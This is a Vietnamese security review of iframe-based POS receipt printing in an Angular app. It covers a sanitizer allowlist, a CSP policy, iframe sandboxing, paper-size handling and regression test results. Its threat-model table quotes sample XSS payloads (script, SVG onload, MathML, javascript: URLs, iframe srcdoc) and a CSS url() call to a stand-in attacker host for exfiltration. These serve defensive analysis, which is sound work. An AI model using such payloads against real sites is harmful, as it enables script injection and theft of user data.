# BÁO CÁO ĐÁNH GIÁ AN TOÀN IN PHIẾU BÁN LẺ (RECEIPT PRINT SECURITY REVIEW)
## Kiểm Tra Toàn Diện Cơ Chế In Hóa Đơn POS, Khử Độc DOM và Ngăn Chặn Mã Độc

- **Phiên bản:** Wave 1.4 Security Review
- **Ngày lập:** 19/11/2026
- **Tác giả:** Angular / PrimeNG Frontend Lead
- **Mục tiêu:** Đánh giá thấu đáo và loại trừ triệt để nguy cơ chèn mã độc (XSS / DOM Injection / CSS Exfiltration) khi in hóa đơn qua iframe, đảm bảo an toàn tuyệt đối cho người dùng và thiết bị POS.
- **Tuân thủ quy chuẩn:** **0 ký tự em-dash (U+2014)** trong toàn bộ tài liệu.

---

## 1. MÔ HÌNH NGUY CƠ BẢO MẬT (THREAT MODEL & ATTACK VECTORS)

Trong quy trình bán hàng tại quầy POS, dữ liệu hóa đơn bao gồm nhiều trường văn bản do người dùng hoặc bên thứ ba cấu hình (tên sản phẩm, SKU, tên cửa hàng, lời chào đầu trang header, lời cảm ơn chân trang footer, các cảnh báo warnings). Khi in hóa đơn qua `iframe` ẩn độc lập, nếu chỉ áp dụng cơ chế lọc đơn giản (Blacklist), kẻ tấn công có thể khai thác các vector sau:

| Vector Tấn Công | Cơ Chế Tấn Công Tiềm Ẩn | Nguy Cơ Thực Tế Nếu Không Kiểm Soát | Giải Pháp Ngăn Chặn Triệt Để (Wave 1.4) |
|---|---|---|---|
| **Script Tag Injection** | Thẻ `<script>alert(1)</script>` trong tên sản phẩm hoặc footer | Thực thi Javascript trong ngữ cảnh iframe | Thẻ `<script>` bị loại bỏ 100% qua Allowlist; CSP `script-src 'none'` chặn ở cấp browser |
| **SVG Script / Event** | `<svg onload="..."><script>...</script></svg>` hoặc thẻ `<foreignObject>` | Trình duyệt thực thi script nhúng trong XML/SVG | Loại bỏ toàn bộ thẻ `<svg>` và các thẻ con; không cho phép nhúng SVG vào bản in |
| **MathML Payload** | `<math><mtext><script>...</script></mtext></math>` | Khai thác bộ phân tích XML MathML để bypass blacklist | Loại bỏ toàn bộ thẻ `<math>`; chỉ cho phép thẻ văn bản thuần túy |
| **Inline Event Handlers** | Các thuộc tính `onload`, `onerror`, `onclick`, `onmouseover` trên thẻ thông thường | Kích hoạt mã độc khi DOM được nạp hoặc khi click | Xóa sạch mọi thuộc tính có tiền tố `on*` đệ quy trên toàn bộ cây DOM |
| **Dangerous URL Schemes** | `href="javascript:..."`, `src="data:text/html,..."`, `action="..."` | Kích hoạt mã Javascript khi tương tác hoặc nạp resource | Xóa sạch các thuộc tính `src`, `srcdoc`, `action`, `formaction`, và loại bỏ URL có `javascript:`, `vbscript:`, `data:` |
| **CSS URL & Expression** | `style="background: url('javascript:...')"` hoặc `url('http://attacker.com/leak')` | Đánh cắp thông tin (CSS data exfiltration) hoặc thực thi mã qua CSS expression | Kiểm tra chuỗi `style`: nếu chứa `url(`, `expression(`, `@import`, `-moz-binding`, toàn bộ thuộc tính style bị hủy bỏ |
| **Nested Iframe Escaping** | `<iframe srcdoc="<script>...</script>">` nhúng trong component | Thoát khỏi phạm vi kiểm soát của iframe cha | Loại bỏ hoàn toàn mọi thẻ `<iframe>`, `<object>`, `<embed>` bên trong nội dung in |

---

## 2. KIẾN TRÚC PHÒNG THỦ ĐA TẦNG (TRIPLE-LAYER SECURITY ARCHITECTURE)

Để không phụ thuộc duy nhất vào bộ lọc Blacklist tự viết, Wave 1.4 đã thiết lập kiến trúc an toàn 3 tầng độc lập bảo vệ lẫn nhau (Defense-in-Depth):

```
+-----------------------------------------------------------------------------------+
|                        TẦNG 1: STRUCTURAL ALLOWLIST SANITIZER                     |
|  - Chỉ chấp nhận danh sách thẻ HTML an toàn đã được phê duyệt (ALLOWED_TAGS)      |
|  - Chỉ giữ thuộc tính đã kiểm định: class, role, aria-label, aria-hidden          |
|  - Xóa triệt để script, svg, math, object, embed, iframe, form, link, meta...     |
|  - Khử độc style inline: cấm url(), expression(), javascript:, @import...        |
+-----------------------------------------------------------------------------------+
                                         │
                                         ▼
+-----------------------------------------------------------------------------------+
|                  TẦNG 2: CONTENT SECURITY POLICY (CSP META TAG)                   |
|  <meta http-equiv="Content-Security-Policy"                                       |
|        content="default-src 'none'; style-src 'unsafe-inline'; script-src 'none'; |
|                 object-src 'none'; base-uri 'none'; form-action 'none';">         |
|  - Browser Engine chặn 100% việc thực thi Javascript ngay cả khi thẻ lọt qua     |
|  - Chặn toàn bộ kết nối mạng bên ngoài, chặn nạp ảnh/font/iframe ngoài luồng      |
+-----------------------------------------------------------------------------------+
                                         │
                                         ▼
+-----------------------------------------------------------------------------------+
|                     TẦNG 3: BROWSER IFRAME SANDBOX ISOLATION                      |
|  frame.setAttribute('sandbox', 'allow-modals allow-same-origin');                 |
|  - allow-modals: Cho phép gọi window.print() mở hộp thoại in của hệ điều hành     |
|  - allow-same-origin: Cho phép trang cha thiết lập DOM ban đầu                    |
|  - TUYỆT ĐỐI KHÔNG CẤP allow-scripts: Đóng băng toàn bộ runtime Javascript       |
+-----------------------------------------------------------------------------------+
```

---

## 3. RÀ SOÁT DỮ LIỆU ĐẦU VÀO VÀ ĐƯỜNG DẪN DỮ LIỆU (DATA PATH AUDIT)

Đã rà soát chi tiết toàn bộ các trường dữ liệu hiển thị trên component `OrderReceiptComponent`:

1. **Tên sản phẩm (`item.name`) và SKU (`item.sku`):**
   - Nạp qua template binding `{{ item.name }}`.
   - Trình biên dịch Angular tự động escape toàn bộ HTML entities thành Text Nodes trong DOM.
   - Khi `ReceiptPrintService` đệ quy sao chép Text Nodes (`Node.TEXT_NODE`), dữ liệu được sao chép nguyên dạng chuỗi ký tự, không phân tích cú pháp lại thành HTML.
2. **Tên chi nhánh (`r.storeName`), Lời chào (`r.header`), Chân trang (`r.footer`):**
   - Nạp qua template binding `{{ r.storeName }}`, `{{ r.header }}`, `{{ r.footer }}`.
   - Hoàn toàn là Text Nodes, không có `innerHTML` hay `document.write`.
3. **Danh sách cảnh báo (`r.warnings`):**
   - Nạp qua vòng lặp `@for (warning of r.warnings; track warning) { <li>{{ warning }}</li> }`.
   - Mỗi cảnh báo là một Text Node nằm trong thẻ `<li>`.
4. **Không sử dụng `innerHTML` hoặc `document.write`:**
   - Trong toàn bộ quá trình in, `ReceiptPrintService` **không bao giờ sử dụng** `doc.write()`, `doc.writeln()` hoặc gán `doc.body.innerHTML = ...`.
   - Toàn bộ việc chèn nội dung vào iframe đều dùng DOM API an toàn: `doc.head.appendChild()` và `doc.body.appendChild()`.

---

## 4. BẢO TOÀN ĐỊNH DẠNG KHỔ GIẤY 58MM / 80MM

Việc siết chặt bảo mật không làm ảnh hưởng đến độ chuẩn xác của khổ in nhiệt POS:

1. **Khổ giấy 58mm:**
   - CSS Page: `@page { size: 58mm auto; margin: 2mm; }`.
   - Chiều rộng section: `width: 54mm; box-sizing: border-box; overflow-wrap: anywhere;`.
   - Cỡ chữ: 11px/1.4 sans-serif rõ nét trên giấy in nhiệt tiêu chuẩn.
2. **Khổ giấy 80mm:**
   - CSS Page: `@page { size: 80mm auto; margin: 2mm; }`.
   - Chiều rộng section: `width: 76mm; box-sizing: border-box; overflow-wrap: anywhere;`.
   - Đầy đủ khoảng trống cho bảng chi tiết sản phẩm, đơn giá, thành tiền và vạch đứt phân cách (`.receipt-line`).
3. **Kiểm tra khổ giấy hợp lệ:**
   - Nếu tham số khổ giấy khác 58 và 80 (ví dụ: `100`), hệ thống lập tức ném lỗi `INVALID_PAPER_SIZE` và hủy thao tác.

---

## 5. TÍNH TRUNG THỰC TRONG THÔNG BÁO GIAO DIỆN

Tuân thủ nguyên tắc không tuyên bố sai lệch về trạng thái thiết bị ngoại vi:
- **Thông báo hiển thị:** *"Đã yêu cầu mở hộp thoại in. Hệ thống không xác nhận giấy đã được in."*
- **Lý do kỹ thuật:** Trình duyệt web thông qua API `window.print()` chỉ có thể gửi lệnh mở hộp thoại in của hệ điều hành. Trình duyệt không có quyền truy cập trực tiếp vào firmware của máy in nhiệt vật lý để biết cuộn giấy đã in ra hết hay bị kẹt giấy/hết giấy. Việc thông báo trung thực giúp thu ngân chủ động kiểm tra khay giấy tại quầy.

---

## 6. BỘ KIỂM THỬ HỒI QUY AN TOÀN (SECURITY REGRESSION SUITE)

Đã thiết lập 8 ca kiểm thử bảo mật chuyên sâu trong `src/app/core/services/orders/receipt-print.service.spec.ts`:

1. `prints only the receipt at 58mm and cleans up after the dialog` (PASS)
2. `prints only the receipt at 80mm and cleans up after the dialog` (PASS)
3. `cleans up when the print dialog fails and does not report success` (PASS)
4. `strips active script tags and inline on-event handlers before appending to iframe` (PASS)
5. `rejects unsupported paper width` (PASS)
6. `strips dangerous SVG and MathML elements from print DOM` (PASS)
7. `sanitizes dangerous inline style injections (CSS url, expression, javascript)` (PASS)
8. `configures strict Content Security Policy meta tag and iframe sandbox` (PASS)

**Kết quả:** 8/8 tests passed 100%, bảo đảm không có lỗ hổng rò rỉ mã độc khi in phiếu.
